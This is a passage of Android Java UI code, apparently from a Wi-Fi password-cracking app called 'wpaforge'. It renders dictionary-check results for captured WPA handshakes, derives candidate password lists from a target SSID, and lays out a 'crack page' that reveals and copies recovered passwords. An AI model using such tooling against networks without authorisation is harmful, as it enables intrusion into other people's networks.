        box.setBackground(roundBgStatic(AmberTheme.OK_BG, AmberTheme.RADIUS_CHIP));
        box.setPadding(px(14), px(12), px(14), px(12));

        final TextView pw = new TextView(this);
        pw.setTextSize(AmberTheme.FS_ACTION);
        pw.setTextColor(AmberTheme.OK);
        pw.setTypeface(Typeface.MONOSPACE);
        pw.setText(maskPw(v.hitPassword));
        box.addView(pw);

        LinearLayout btns = new LinearLayout(this);
        btns.setOrientation(LinearLayout.HORIZONTAL);
        final Button toggle = AmberTheme.action(this, dp, L.s("显示", "Reveal"), AmberTheme.BTN_NEUTRAL);
        final boolean[] shown = {false};
        toggle.setOnClickListener(x -> {
            shown[0] = !shown[0];
            pw.setText(shown[0] ? v.hitPassword : maskPw(v.hitPassword));
            toggle.setText(L.s(shown[0] ? "隐藏" : "显示", shown[0] ? "Hide" : "Reveal"));
        });
        Button copy = AmberTheme.action(this, dp, L.s("复制", "Copy"), AmberTheme.BTN_NEUTRAL);
        copy.setOnClickListener(x -> {
            try {
                android.content.ClipboardManager cm = (android.content.ClipboardManager)
                        getSystemService(CLIPBOARD_SERVICE);
                if (cm != null) {
                    cm.setPrimaryClip(android.content.ClipData.newPlainText("wpaforge", v.hitPassword));
                    Toast.makeText(this, L.s("已复制", "Copied"), Toast.LENGTH_SHORT).show();
                }
            } catch (Throwable ignored) {
            }
        });
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        blp.rightMargin = px(10);
        btns.addView(toggle, blp);
        btns.addView(copy);
        box.addView(btns, topGap(8));
        return box;
    }

    /**
     * 渲染常驻结果卡。
     *
     * <p>比 1.9.43 多两样东西：**字典来源 + 内容指纹/文件指纹**，以及未命中时的
     * 明确解释。没有指纹时事后只能看到"07 通用口令榜 · 3336 条"，
     * 无法回答"这次跑的到底是哪一份内容"。
     */
    private void renderOfflineVerdict() {
        if (offResult == null) return;
        offResult.removeAllViews();
        final io.github.wlmosv_png.wpaforge.audit.OfflineVerdict v = lastVerdict;

        TextView title = new TextView(this);
        title.setTextSize(AmberTheme.FS_ACTION);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));

        if (!v.hasResult()) {
            // 「盘上存过但解不开」必须和「从没跑过」分开说，否则用户以为结果凭空消失。
            title.setText(verdictLoadFailed
                    ? L.s("\u26a0 上次的结果记录损坏了（已忽略）",
                          "\u26a0 The stored result was corrupted (ignored)")
                    : L.s("还没有跑过", "No run yet"));
            title.setTextColor(verdictLoadFailed ? AmberTheme.WARN : AmberTheme.TEXT_DIM);
            offResult.addView(title);
            TextView hint = new TextView(this);
            hint.setText(L.s("跑一次之后，结论、材料、字典与耗时会固定显示在这里，"
                            + "切换页面或重开应用都不会丢。",
                    "After one run the verdict, material, dictionary and timing stay here "
                            + "across page switches and restarts."));
            hint.setTextSize(AmberTheme.FS_SMALL);
            hint.setTextColor(AmberTheme.TEXT_FAINT);
            hint.setLineSpacing(px(4), 1f);
            offResult.addView(hint, topGap(6));
            return;
        }

        int color = verdictColor(v.state);
        title.setText(verdictLabel(v));
        title.setTextColor(color);
        offResult.addView(title);

        // ★ 这条结果与「当前材料 / 当前字典」是否同源，必须写在最显眼的位置。
        //   否则用户看到的就是「页面上有个 1937/13255，不知道跑的是不是我手上这份」。
        io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Match match = resultMatch(v);
        if (match != io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Match.NO_RESULT) {
            offResult.addView(matchBadge(match, v), topGap(8));
            if (match != io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Match.SAME
                    && workbench.canStart()) {
                Button again = rowAction(L.s("用当前选择再跑一次", "Run again with the current pick"));
                again.setOnClickListener(x -> startOfflineRun());
                offResult.addView(again, topGap(6));
            }
        }

        String mat = v.fileName;
        String ms = v.materialSummary();
        if (!ms.isEmpty()) mat = mat + "  ·  " + ms;
        offResult.addView(kvRow(L.s("结果用的材料", "Material used"), mat), topGap(6));
        offResult.addView(kvRow(L.s("材料摘要", "Digest"), v.materialKind.isEmpty()
                ? "\u2014" : v.materialKind
                + (v.ssid.isEmpty() ? "" : " · SSID " + v.ssid)), topGap(3));
        offResult.addView(kvRow(L.s("字典", "Dictionary"),
                (v.dictName.isEmpty() ? L.s("(未命名)", "(unnamed)") : v.dictName)
                        + "  ·  " + v.dictSize + L.s(" 条", " entries")), topGap(3));
        offResult.addView(kvRow(L.s("字典来源", "Dict source"),
                v.dictSource.isEmpty() ? "\u2014" : sourceLabel(v.dictSource)), topGap(3));
        offResult.addView(kvRow(L.s("字典指纹", "Dict id"),
                v.dictFingerprint.isEmpty() ? "\u2014" : v.dictFingerprint), topGap(3));
        offResult.addView(kvRow(L.s("文件指纹", "File id"),
                v.dictFileId.isEmpty() ? L.s("未落盘", "not on disk") : v.dictFileId), topGap(3));
        offResult.addView(kvRow(L.s("完成", "Tested"),
                v.tested + " / " + v.dictSize + "  (" + pct(v.tested, v.dictSize) + ")"), topGap(3));
        offResult.addView(kvRow(L.s("耗时", "Elapsed"), fmtDuration(v.elapsedMs)), topGap(3));
        offResult.addView(kvRow(L.s("完成时间", "Finished"), fmtStamp(v.finishedAt)), topGap(3));

        if (!v.note.isEmpty()) {
            TextView n = new TextView(this);
            n.setText(v.note);
            n.setTextSize(AmberTheme.FS_SMALL);
            n.setTextColor(color);
            n.setLineSpacing(px(4), 1f);
            offResult.addView(n, topGap(6));
        }

        if (v.state == io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.HIT) {
            offResult.addView(hitRow(v), topGap(10));
        }

        // 未命中必须解释清楚"这只代表什么"，否则用户会以为密码一定很安全。
        if (v.state == io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.MISS) {
            TextView ex = new TextView(this);
            ex.setText(L.s(
                    "本次字典中的候选口令均未匹配，不代表目标密码不存在于其他字典"
                            + "或其他候选集合中。",
                    "None of the candidates in this dictionary matched. That does not mean the "
                            + "password is absent from other dictionaries or candidate sets."));
            ex.setTextSize(AmberTheme.FS_SMALL);
            ex.setTextColor(TEXT_DIM);
            ex.setLineSpacing(px(4), 1f);
            ex.setBackground(roundBgStatic(AmberTheme.SUNKEN, AmberTheme.RADIUS_CHIP));
            ex.setPadding(px(13), px(11), px(13), px(11));
            offResult.addView(ex, topGap(8));
        }
        if (v.state == io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.State.CANCELLED) {
            TextView ex = new TextView(this);
            ex.setText(L.s("这次没有跑完字典，什么结论都下不了 —— 既不是命中，也不是未命中。",
                    "The dictionary was not exhausted, so nothing can be concluded - it is neither "
                            + "a hit nor a miss."));
            ex.setTextSize(AmberTheme.FS_SMALL);
            ex.setTextColor(TEXT_DIM);
            ex.setLineSpacing(px(4), 1f);
            offResult.addView(ex, topGap(8));
        }

        offResult.addView(kvRow(L.s("结果标识", "Run id"),
                resultIdOf(v)), topGap(8));

        if (lastReport != null) {
            Button detail = rowAction(L.s("查看材料详情", "Material details"));
            detail.setOnClickListener(x -> showMaterialDetail());
            offResult.addView(detail, topGap(10));
        }
        Button clear = rowAction(L.s("清除这条结果", "Clear this result"));
        clear.setOnClickListener(x -> {
            lastReport = null;
            lastEntry = null;
            setVerdict(io.github.wlmosv_png.wpaforge.audit.OfflineVerdict.none());
            renderOfflineVerdict();
        });
        offResult.addView(clear, topGap(2));
    }

    /** 当前选中的材料与最近一次结果是同一份吗（材料 + 字典两个维度）。 */
    private io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Match resultMatch(
            io.github.wlmosv_png.wpaforge.audit.OfflineVerdict v) {
        io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e = lastEntry;
        int idx = workbench.selectedIndex();
        boolean picked = e != null && idx >= 0 && workbench.materialImported();
        return workbench.matchOf(v,
                picked ? workbench.materialName() : "",
                picked ? kindOf(e) : "",
                picked ? e.ssidLabel() : "",
                picked ? io.github.wlmosv_png.wpaforge.audit.Hc22000.hexMac(e.apMac) : "");
    }

    /** 一致性徽标：一句话说清这条结果与当前选择的关系。 */
    private View matchBadge(io.github.wlmosv_png.wpaforge.audit.AuditWorkflow.Match m,
                            io.github.wlmosv_png.wpaforge.audit.OfflineVerdict v) {
        String text;
        int fg, bg;
        String curMat = workbench.materialImported()
                ? L.f("%s（%s）", "%s (%s)", workbench.materialName(),
                      lastEntry == null ? "-" : kindOf(lastEntry))
                : L.s("当前没有选中任何材料", "no material selected now");
        String resMat = L.f("%s（%s）", "%s (%s)",
                v.fileName.isEmpty() ? L.s("(未记录)", "(unrecorded)") : v.fileName,
                v.materialKind.isEmpty() ? "-" : v.materialKind);
        switch (m) {
            case SAME:
                text = L.s("\u2713 这条结果就是当前材料 + 当前字典，可以直接采信。",
                        "\u2713 This result uses the material and dictionary selected right now.");
                fg = AmberTheme.OK;
                bg = AmberTheme.OK_BG;
                break;
            case MATERIAL_CHANGED:
                text = L.s("\u26a0 这条结果不是当前材料：结果来自 " + resMat
                                + "；现在选中的是 " + curMat
                                + "。要看当前材料的结果，请再跑一次。",
                        "\u26a0 This result is NOT for the current material: it came from "
                                + resMat + "; you have " + curMat + " selected now. Run again "
                                + "for the current material.");
                fg = AmberTheme.WARN;
                bg = AmberTheme.WARN_BG;
                break;
            case DICT_CHANGED:
                text = L.s("\u26a0 字典已更换：这条结果用的是「"
                                + io.github.wlmosv_png.wpaforge.audit.AuditWorkflow
                                        .verdictDictLabelFull(v)
                                + "」；当前字典是「" + workbench.currentDictLabel() + "」。",
                        "\u26a0 The dictionary changed: this result used \""
                                + io.github.wlmosv_png.wpaforge.audit.AuditWorkflow
                                        .verdictDictLabelFull(v)
                                + "\"; the current one is \""
                                + workbench.currentDictLabel() + "\".");
                fg = AmberTheme.WARN;
                bg = AmberTheme.WARN_BG;
                break;
            case BOTH_CHANGED:
                text = L.s("\u26a0 材料与字典都已更换：这条结果来自 " + resMat + " + 「"
                                + io.github.wlmosv_png.wpaforge.audit.AuditWorkflow
                                        .verdictDictLabelFull(v) + "」。",
                        "\u26a0 Both changed: this result came from " + resMat + " + \""
                                + io.github.wlmosv_png.wpaforge.audit.AuditWorkflow
                                        .verdictDictLabelFull(v) + "\".");
                fg = AmberTheme.WARN;
                bg = AmberTheme.WARN_BG;
                break;
            default:
                // NO_RESULT 到不了这里（调用方已经挡掉），给一句中性兜底而不是留空。
                text = L.s("这条结果与当前选择的关系无法判断。",
                        "The relation to your current selection cannot be decided.");
                fg = AmberTheme.TEXT_DIM;
                bg = AmberTheme.SUNKEN;
                break;
        }
        TextView t = new TextView(this);
        t.setText(text);
        t.setTextSize(AmberTheme.FS_SMALL);
        t.setTextColor(fg);
        t.setLineSpacing(px(4), 1f);
        t.setBackground(roundBgStatic(bg, AmberTheme.RADIUS_CHIP));
        t.setPadding(px(13), px(11), px(13), px(11));
        return t;
    }

    /** 结果的可追溯标识：状态 + 字典指纹 + 完成时间，三点定位一次运行（不含密码）。 */
    private static String resultIdOf(io.github.wlmosv_png.wpaforge.audit.OfflineVerdict v) {
        String id = v.dictFingerprint.isEmpty() ? "--------" : v.dictFingerprint;
        return v.state.name() + " · " + id + " · " + v.finishedAt;
    }

    /** 材料详情弹窗：字段 + 完整度诊断。 */
    private void showMaterialDetail() {
        io.github.wlmosv_png.wpaforge.audit.MaterialDoctor.Report rep = lastReport;
        if (rep == null) return;
        StringBuilder sb = new StringBuilder();
        sb.append(rep.summary()).append("\n\n");
        for (String[] f : rep.facts) {
            sb.append(f[0]).append(": ").append(f[1]).append("\n");
        }
        if (!rep.warnings.isEmpty()) {
            sb.append("\n").append(L.s("警告:", "Warnings:")).append("\n");
            for (String w : rep.warnings) sb.append("· ").append(w).append("\n");
        }
        if (!rep.blockers.isEmpty()) {
            sb.append("\n").append(L.s("阻断项:", "Blockers:")).append("\n");
            for (String b : rep.blockers) sb.append("· ").append(b).append("\n");
        }
        io.github.wlmosv_png.wpaforge.ui.NetDialog.textInfo(this,
                L.s("材料详情", "Material details"), sb.toString());
    }

    /** 用材料里的 SSID 派生字典 —— 必须经用户确认，绝不擅自换字典。 */
    private void confirmDeriveFromMaterial() {
        final io.github.wlmosv_png.wpaforge.audit.Hc22000.Entry e = lastEntry;
        if (e == null || e.ssid == null || e.ssid.isEmpty()) return;
        if (!e.ssidExact) {
            // 非 UTF-8 的 SSID 不能用文本派生；说明原因，而不是静默产出乱码候选。
            io.github.wlmosv_png.wpaforge.ui.NetDialog.info(this,
                    L.s("这条 SSID 不能用于派生", "This SSID cannot be used for derivation"),
                    L.s("它的 SSID 不是合法 UTF-8（常见于中文路由器，如 GBK 编码），"
                                    + "按文本派生只会产出乱码候选。\n\n"
                                    + "离线校验本身不受影响 —— 材料和口令比对用的是原始字节。\n"
                                    + "需要字典的话，用「更换字典」选一本，或「内置生成器」造一本通用表。",
                            "Its SSID is not valid UTF-8 (common on Chinese routers, e.g. GBK), "
                                    + "and text derivation would only produce garbage candidates.\n\n"
                                    + "The offline check itself is unaffected - the material and "
                                    + "candidates are compared using the raw bytes.\n"
                                    + "For a dictionary, use \"Change dictionary\" or the built-in "
                                    + "generator."));
            return;
        }
        new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                L.s("按此目标派生字典", "Derive a dictionary from this target"),
                L.f("将把当前字典替换为按「%s」派生的候选。\n"
                                + "当前字典: %s（%d 条）\n\n确定要替换吗？",
                        "This replaces the current dictionary with candidates derived from \"%s\".\n"
                                + "Current: %s (%d entries)\n\nProceed?",
                        e.ssid,
                        currentDictName.isEmpty() ? L.s("未命名", "unnamed") : currentDictName,
                        dictCount()))
                .setPositive(L.s("派生并替换", "Derive and replace"), d -> deriveForSsid(e.ssid))
                .setNegative(L.s("取消", "Cancel"), null)
                .show();
    }

    /**
     * 按材料里的 SSID 派生候选并替换当前字典。
     *
     * <p>材料是从别处抓来的，本机未必扫到过这个 SSID，所以造一个最小 NetRecord
     * （只有 SSID，其余留空）喂给同一条 {@code TargetDictBuilder} —— 与破解页
     * 「按目标派生」共用实现，行为不会两头漂移。
     *
     * <p><b>必须经用户确认才会走到这里</b>，且会覆盖当前字典，所以调用方要先弹确认。
     */
    private void deriveForSsid(final String ssid) {
        if (ssid == null || ssid.isEmpty()) return;
        /* 1.9.114：开头不切跑法。 */
        // 线索在**点击那一刻**读一次并固定下来（与「按目标派生」同一条纪律）：
        // 线程里再读就可能与用户看到的状态不一致。
        final io.github.wlmosv_png.wpaforge.audit.SeedModel seeds = seedModelForSsid(ssid);
        dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO,
                L.s("材料 SSID", "capture SSID"),
                L.f("正在按材料 SSID「%s」派生…",
                        "Deriving candidates from capture SSID \"%s\"...", ssid), null);
        new Thread(() -> {
            final io.github.wlmosv_png.wpaforge.core.NetRecord fake =
                    new io.github.wlmosv_png.wpaforge.core.NetRecord(
                            ssid, "", -127, 2437,
                            io.github.wlmosv_png.wpaforge.core.NetRecord.Security.UNKNOWN,
                            false, "");
            // **必须带 SeedModel**（见 seedModelForSsid 的注释）：SSID 派生在
            // TargetDictBuilder 里是「seeds != null && seeds.useSsid」才生效的。
            // 旧实现调的是两参重载（seeds == null），于是「按材料 SSID 派生」
            // 实际产出的是与 SSID 毫无关系的通用弱口令表。
            final io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder.Result r =
                    io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder.build(
                            fake, Prefs.deriveBudget(this), null, seeds,
                            io.github.wlmosv_png.wpaforge.audit.CnHot.load(this));
            // 落盘前**不**按本目标的 triedSet 过滤：材料是从别处抓来的，
            // 它对应的网络不一定是破解页当前选中的那个；拿别的网络的已试集合
            // 去剔候选会静默丢料（这正是"界面显示 A、实际跑 B"的一类来源）。
            final java.util.List<Candidate> fresh =
                    new java.util.ArrayList<>(r.candidates);
            final String nm = io.github.wlmosv_png.wpaforge.audit.DerivedDicts
                    .targetedName(ssid, "");
            // 材料 SSID 派生同样含画像 → 私有目录
            final String path = saveDictToFile(fresh, nm, true);
            final int n = fresh.size();
            ui.post(() -> {
                if (n == 0) {
                    // 派生失败/为空：**当前字典原样不动**，不留半截状态。
                    dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.WARN,
                            ssid, L.s("派生结果为空，当前字典保持不变。",
                                    "Derivation produced nothing; dictionary unchanged."), null);
                    Toast.makeText(this, L.s("派生结果为空，字典保持不变",
                            "Derivation produced nothing; dictionary unchanged"),
                            Toast.LENGTH_SHORT).show();
                    return;
                }
                if (path == null || path.isEmpty()) {
                    dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.FAIL, ssid,
                            L.s("派生结果无法写入字典目录，当前字典保持不变。",
                                    "Derived candidates could not be written; "
                                            + "dictionary unchanged."), null);
                    Toast.makeText(this, L.s("写入失败，字典保持不变",
                            "Write failed; dictionary unchanged"), Toast.LENGTH_LONG).show();
                    return;
                }
                applyUserDict(fresh, nm, path, SRC_PROFILE);
                dictLine(io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.OK, nm,
                        L.f("已按「%s」派生 %d 条并替换当前字典（离线校验将使用这一本）",
                                "Derived %d candidates from \"%s\"; the offline check will use "
                                        + "this dictionary",
                                ssid, n),
                        L.f("文件: %s\n内容指纹: %s\n文件指纹: %s%s",
                                "File: %s\nContent id: %s\nFile id: %s%s",
                                path.isEmpty() ? L.s("未落盘（写入失败）",
                                        "not on disk (write failed)") : path,
                                workbench.dictionary().fingerprint(),
                                workbench.dictionary().fileId().isEmpty()
                                        ? "\u2014" : workbench.dictionary().fileId(),
                                r.explanation.isEmpty() ? "" : "\n" + r.explanation));
            });
        }, "wpaforge-derive-from-material").start();
    }

    // ---------------- 试连页 ----------------

    /**
     * 破解页。
     *
     * 布局分三段：
     *   顶部  三行紧凑状态（目标 / 字典 / 执行方式）+ 进度条  —— 固定，不随滚动
     *   中部  候选流                                        —— 唯一可滚动区
     *   底部  开始 / 暂停 / 停止                              —— 固定，永远可见
     *
     * 这样做的原因：跑起来之后用户最常做的是「看进度」和「按停止」，
     * 这两个都不该需要先滚动才能看到。
     */
    /**
     * 破解页 —— Obsidian Amber 重构。
     *
     * <h3>结构（自上而下四张卡）</h3>
     * <pre>
     *   ① 网络信息卡   第一层 名称 + 安全类型胶囊；第二层 信号 · 信道 · 频段 · 执行通道
     *   ② 字典卡       名称 + 条数
     *   ③ 任务进度卡   当前状态（大字） + 完成度（超大数字） + 已完成/总数 + 进度条 + 速率/剩余
     *   ④ 状态与事件卡 当前候选（等宽大字） + 攻击流工具条 + 可滚动日志 + 空状态引导
     *   ⑤ 底部操作卡   开始（琥珀）/ 暂停（中性）/ 停止（克制红） + 可用性说明
     * </pre>
     *
     * <h3>约束</h3>
     * 所有字段名、点击回调、日志筛选语义、按钮回调**与改版前完全一致** ——
     * 这一版只重排布局、统一配色与尺寸，不碰任何业务逻辑。
     */
    private void buildConnectTab() {
        final float R = AmberTheme.RADIUS_CARD;

        /* 重启后恢复上次的当前字典（2026-12-05，P1）。
         *
         * restoreDictIfPossible() 此前只在 buildAuditTab() 里调用 ——
         * 于是应用重开后：审计页能看到「已恢复上次使用的字典」，
         * 破解页却仍显示「未选择」。同一份持久化快照，两个页面结论相反。
         *
         * 真机实测：prefs 里 dict_current_snapshot 存在且文件 sha256 完全一致，
         * 破解页仍然要用户重新选一次。
         *
         * 该方法自身有幂等保护（currentDict 非空直接 return），
         * 且只读快照 + 校验文件指纹，重复调用安全。
         */
        restoreDictIfPossible();

        // ================= ① 网络信息卡 =================
        LinearLayout netCard = AmberTheme.card(this, dp, R);

        LinearLayout netTop = new LinearLayout(this);
        netTop.setOrientation(LinearLayout.HORIZONTAL);
        netTop.setGravity(Gravity.CENTER_VERTICAL);

        connectTargetView = new TextView(this);
        connectTargetView.setTextSize(AmberTheme.FS_TITLE);
        connectTargetView.setTextColor(TEXT);
        connectTargetView.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        // 长网络名必须能截断：改版前它和 dBm/ch/安全类型挤在一行，
        // 名字一长就把右边的指标挤出屏幕。
        connectTargetView.setSingleLine(true);
        connectTargetView.setEllipsize(TextUtils.TruncateAt.END);
        connectTargetView.setOnClickListener(v -> showTargetPicker());
        netTop.addView(connectTargetView, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        netSecChip = new TextView(this);
        netSecChip.setTextSize(AmberTheme.FS_LABEL);
        netSecChip.setTextColor(ACCENT);
        netSecChip.setLetterSpacing(0.06f);
        netSecChip.setPadding(px(9), px(3), px(9), px(3));
        netSecChip.setBackground(roundBg(AmberTheme.ACCENT_BG, AmberTheme.RADIUS_CHIP));
        netSecChip.setVisibility(View.GONE);
        LinearLayout.LayoutParams secLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        secLp.leftMargin = px(10);
        netTop.addView(netSecChip, secLp);

        // 「?」说明入口：放在第一张卡的顶行最右 —— 那是视线的第一落点，
        // 又用弱灰小图标不抢主按钮的位置（它是"说明"，不是操作）。
        ImageView help = new ImageView(this);
        help.setImageDrawable(DictIcons.sized(DictIcons.Kind.HELP,
                AmberTheme.ACCENT, dp, 20f));
        help.setContentDescription(L.s("说明", "Help"));
        // 显式尺寸，不用 WRAP_CONTENT —— 上一版就是栽在这里：
        // DictIcons 没有 intrinsic size 时 ImageView 按 0 测量，图标只剩几个像素
        help.setPadding(px(9), px(9), px(9), px(9));
        help.setBackground(roundBg(AmberTheme.CARD_3, AmberTheme.RADIUS_CHIP));
        LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(px(38), px(38));
        hlp.leftMargin = px(8);
        help.setLayoutParams(hlp);
        help.setOnClickListener(v -> showCrackHelp());
        netTop.addView(help);

        netCard.addView(netTop);

        // 第二层：信号 · 信道 · 频段（等宽，数字能对齐）
        netMetaView = new TextView(this);
        netMetaView.setTextSize(AmberTheme.FS_BODY);
        netMetaView.setTextColor(AmberTheme.TEXT_DIM);
        netMetaView.setTypeface(Typeface.MONOSPACE);
        netMetaView.setSingleLine(true);
        netMetaView.setEllipsize(TextUtils.TruncateAt.END);
        LinearLayout.LayoutParams nmlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        nmlp.topMargin = px(7);
        netCard.addView(netMetaView, nmlp);

        /* 第三层：BSSID（1.9.100）。
         *
         * 同名同 SSID 的多台 AP 是现场常态（mesh / 双频同名的 2.4G 口）。
         * 只给 SSID 等于让用户在两套进度之间猜。
         * 等宽小字、弱色：它是「核对用」的信息，不该跟 SSID 抢视觉。 */
        netBssidView = new TextView(this);
        netBssidView.setTextSize(AmberTheme.FS_MICRO);
        netBssidView.setTextColor(AmberTheme.TEXT_FAINT);
        netBssidView.setTypeface(Typeface.MONOSPACE);
        netBssidView.setSingleLine(true);
        netBssidView.setEllipsize(TextUtils.TruncateAt.END);
        netBssidView.setVisibility(View.GONE);
        LinearLayout.LayoutParams nblp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        nblp.topMargin = px(3);
        netCard.addView(netBssidView, nblp);

        // 第二层之二：执行通道 / 每次耗时（沿用 updateConnectMode 的既有实现）
        connectModeView = new TextView(this);
        connectModeView.setTextSize(AmberTheme.FS_BODY);
        connectModeView.setTextColor(TEXT_DIM);
        connectModeView.setSingleLine(false);
        connectModeView.setMaxLines(2);
        // 不可点：只有一种执行方式，点开弹「仅支持 Root」是噪音。
        connectModeView.setClickable(false);
        connectModeView.setFocusable(false);
        LinearLayout.LayoutParams cmlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        cmlp.topMargin = px(4);
        netCard.addView(connectModeView, cmlp);

        pageConnect.addView(netCard, cardLp(0));

        // ================= ② 字典卡 =================
        LinearLayout dictCard = AmberTheme.card(this, dp, R);
        dictCard.addView(AmberTheme.label(this, L.s("字典", "DICTIONARY")));
        connectDictView = new TextView(this);
        connectDictView.setTextSize(AmberTheme.FS_STATE);
        connectDictView.setTextColor(TEXT_DIM);
        connectDictView.setSingleLine(true);
        /* 省略号仍用 END（2026-12-05）。
         *
         * 英文 "Targeted · B214 · d710dbcf   ·   116 entries" 太长时
         * 末尾的「116 entries」会被截掉 —— 而那是用户最想看的数。
         *
         * 试过改 MIDDLE，但 `SavedWifiUiTest` 明确禁止整页出现 MIDDLE
         * 省略（历史约定：口令行被 MIDDLE 挖掉中段会让用户认不出密码）。
         * 所以不改省略方式，改**文案结构**：
         * 把条数从 connectDictView 里拿掉，交给下面的 dictStatus 行
         * （它本来就写「Current dictionary: profile-derived · 116 entries」）。
         * 这样 connectDictView 只显示名字，截断也不丢关键数字。 */
        connectDictView.setEllipsize(TextUtils.TruncateAt.END);
        /* 「字典」这一行**永远**进字典选择（1.9.112）。
         *
         * <h4>为什么不再按模式分流</h4>
         * 2026-12-20 第二轮反馈（用户原话）：
         *   「我点了停止之后，再点选择字典就会出现多字典的那个界面……
         *     如果我选了多字典那正常，可是我没选多字典，我要选择是用字典的方法，
         *     怎么能跳到那里去呢……用户如果要换一种方式，那每次跳进来岂不是很无理」
         *
         * 上一版按 {@code planModeActive()} 分流 —— 逻辑上"同源"了，
         * 但**语义仍然错**：用户点的是「字典」，就该看到字典。计划是另一件事。
         * 入口一旦劫持，用户在两个概念之间被迫来回猜。
         *
         * 现在：字典 = 字典（永远）；
         *      计划 = 进度卡里的计划行 + 字典页里的「多字典计划…」明确入口。 */
        connectDictView.setOnClickListener(v -> showDictSource());
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        dlp.topMargin = px(5);
        dictCard.addView(connectDictView, dlp);

        /* 字典状态行（2026-12-05）。
         *
         * <h4>为什么要补这一行</h4>
         * `dictStatus` 字段从声明起就没被赋过 TextView —— `updateDictStatus()`
         * 第一行就是 `if (dictStatus == null) return;`，于是它的 **20 处调用
         * 全部空转**，「当前字典: 画像派生 · 120 条（其中 84 条本目标跑过，
         * 将自动跳过）」这行 UI 从来没有存在过。
         *
         * 直接后果：用户看不到「这本字典里有 N 条会被跳过」，
         * 只能在点「开始」时靠弹窗才知道（MainActivity:13840 附近）。
         *
         * 现在把它接上：字典卡里 connectDictView 下面一行小字。
         * 内容仍然全部来自 `updateDictStatus()`（真实数据），
         * 不是新造的状态。 */
        dictStatus = new TextView(this);
        dictStatus.setTextSize(AmberTheme.FS_LABEL);
        dictStatus.setTextColor(AmberTheme.TEXT_FAINT);
        // 这行信息比 connectDictView 长（含「其中 N 条将跳过」），允许两行
        dictStatus.setMaxLines(2);
        dictStatus.setEllipsize(TextUtils.TruncateAt.END);
        /* 状态行**不再**充当计划入口（1.9.112）。
         *
         * 1.9.111 把「上一份计划已结束」做成可点，想给旧计划留个出口 ——
         * 结果用户点它又进了管理页，于是有了「怎么老是跳到那里去」的第二轮反馈。
         *
         * 现在状态行是**纯信息**：不给它绑点击，也不在它上面写字引诱点击。
         * 旧计划的入口移到两个语义明确的地方：
         *   ① 进度卡里的计划行（有活动计划时显示，可点）；
         *   ② 字典选择页底部的「多字典计划（N 本）…」。 */
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        slp.topMargin = px(3);
        dictCard.addView(dictStatus, slp);
        pageConnect.addView(dictCard, cardLp(AmberTheme.GAP_CARD));

        /* 破解页**不再展示任何 Wi-Fi 开关状态**（2026-11-03）。
         *
         * 曾经这里有一条"请先打开 Wi-Fi 开关"的红字提示。问题是：执行链为了
         * 强制重新关联，会短暂关/开 Wi-Fi，系统开关查询在这个窗口里读到 false
         * —— 于是**手机明明开着 Wi-Fi，破解页却闪一下红字**（用户实测到过，
         * 会让人怀疑设备或软件执行条件）。
         *
         * 破解页的职责不是报系统开关状态；真正的环境安全检查在 RootProber
         * （开跑前）与执行引擎（关联失败即判失败/阻塞）里，一条都没动。 */

        // ================= ③ 命中卡（命中时才显示） =================
        hitCard = new LinearLayout(this);
        hitCard.setOrientation(LinearLayout.VERTICAL);
        hitCard.setPadding(px(AmberTheme.PAD_H), px(AmberTheme.PAD_V),
                px(AmberTheme.PAD_H), px(AmberTheme.PAD_V));
        hitCard.setBackground(roundBgStatic(AmberTheme.OK_BG, R));
        hitCard.setVisibility(View.GONE);

        LinearLayout hitTop = new LinearLayout(this);
        hitTop.setOrientation(LinearLayout.HORIZONTAL);
        hitTop.setGravity(Gravity.CENTER_VERTICAL);
        TextView hitTitle = new TextView(this);
        hitTitle.setTextSize(AmberTheme.FS_MONO);
        hitTitle.setTextColor(OK_GREEN);
        hitTitle.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        hitTop.addView(hitTitle, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        TextView hitCopy = new TextView(this);
        hitCopy.setText(L.s("复制", "Copy"));
        hitCopy.setTextSize(AmberTheme.FS_SMALL);
        hitCopy.setTextColor(ACCENT);
        hitCopy.setPadding(px(10), px(4), px(10), px(4));
        hitCopy.setBackground(roundBg(AmberTheme.ACCENT_BG, AmberTheme.RADIUS_CHIP));
        hitCopy.setClickable(true);
        hitCopy.setFocusable(true);
        hitCopy.setOnClickListener(v -> {
            String pw = hitPw == null ? "" : hitPw.getText().toString();
            if (pw.isEmpty()) return;
